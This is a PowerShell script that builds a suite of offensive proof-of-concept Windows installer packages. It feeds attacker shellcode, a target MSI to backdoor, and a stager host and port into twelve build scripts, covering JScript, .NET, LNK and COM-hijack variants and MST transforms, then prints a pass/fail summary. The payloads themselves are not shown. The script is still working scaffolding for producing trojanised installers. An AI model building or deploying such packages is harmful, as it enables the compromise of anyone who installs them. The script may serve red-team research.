param(
    [string]$Shellcode,
    [string]$TargetMsi,
    [string]$Arch = "auto",
    [string]$InstallDir,
    [string]$StagerHost,
    [int]$StagerPort
)

$ErrorActionPreference = "Stop"
$baseDir = Split-Path -Parent $PSScriptRoot

$pocs = @(
    @{ Type = "MSI"; Name = "1-exe" }
    @{ Type = "MSI"; Name = "2-jscript" }
    @{ Type = "MSI"; Name = "3-post-actions" }
    @{ Type = "MSI"; Name = "4-dotnet" }
    @{ Type = "MSI"; Name = "5-lnk" }
    @{ Type = "MSI"; Name = "6-com-hijack" }
    @{ Type = "MSI"; Name = "7-dotnet-backdoor" }
    @{ Type = "MST"; Name = "1-exe" }
    @{ Type = "MST"; Name = "2-jscript" }
    @{ Type = "MST"; Name = "3-post-actions" }
    @{ Type = "MST"; Name = "4-dotnet" }
    @{ Type = "MST"; Name = "5-lnk" }
)

$pass = 0
$fail = 0
$results = @()

foreach ($poc in $pocs) {
    $label = "$($poc.Type) $($poc.Name)"
    $subfolder = if ($poc.Type -eq "MSI") { "msi" } else { "mst" }
    $script = Join-Path $baseDir "pocs\$subfolder\$($poc.Name)\build.ps1"

    Write-Host "`n========================================" -ForegroundColor White
    Write-Host "  $label" -ForegroundColor Cyan
    Write-Host "========================================" -ForegroundColor White

    $buildArgs = @{}

    if ($poc.Name -ne "6-com-hijack" -and $Shellcode) {
        $buildArgs["Shellcode"] = $Shellcode
    }

    if ($poc.Type -eq "MST" -or $poc.Name -eq "7-dotnet-backdoor") {
        if ($TargetMsi) { $buildArgs["TargetMsi"] = $TargetMsi }
    }

    if ($Arch -ne "auto") {
        $buildArgs["Arch"] = $Arch
    }

    if ($InstallDir -and $poc.Name -ne "7-dotnet-backdoor" -and $poc.Type -eq "MSI" -and $poc.Name -ne "6-com-hijack") {
        $buildArgs["InstallDir"] = $InstallDir
    }

    if ($StagerHost -and $poc.Name -in @("3-post-actions", "5-lnk")) {
        $buildArgs["StagerHost"] = $StagerHost
    }

    if ($StagerPort -and $poc.Name -in @("3-post-actions", "5-lnk")) {
        $buildArgs["StagerPort"] = $StagerPort
    }

    try {
        $global:LASTEXITCODE = 0
        & $script @buildArgs
        $buildDir = Join-Path (Split-Path $script) "build"
        if (-not (Test-Path $buildDir) -or (Get-ChildItem $buildDir -File).Count -eq 0) {
            throw "build directory empty or missing"
        }
        Write-Host "[+] $label - OK" -ForegroundColor Green
        $results += @{ Label = $label; Status = "OK" }
        $pass++
    } catch {
        Write-Host "[X] $label - FAILED: $_" -ForegroundColor Red
        $results += @{ Label = $label; Status = "FAIL"; Error = "$_" }
        $fail++
    }
}

Write-Host "`n========================================" -ForegroundColor White
Write-Host "  BUILD SUMMARY: $pass OK, $fail failed" -ForegroundColor $(if ($fail -eq 0) { "Green" } else { "Yellow" })
Write-Host "========================================" -ForegroundColor White

foreach ($r in $results) {
    $color = if ($r.Status -eq "OK") { "Green" } else { "Red" }
    $line = "  [{0}] {1}" -f $r.Status, $r.Label
    if ($r.Error) { $line += " - $($r.Error)" }
    Write-Host $line -ForegroundColor $color
}

if ($fail -gt 0) { exit 1 }
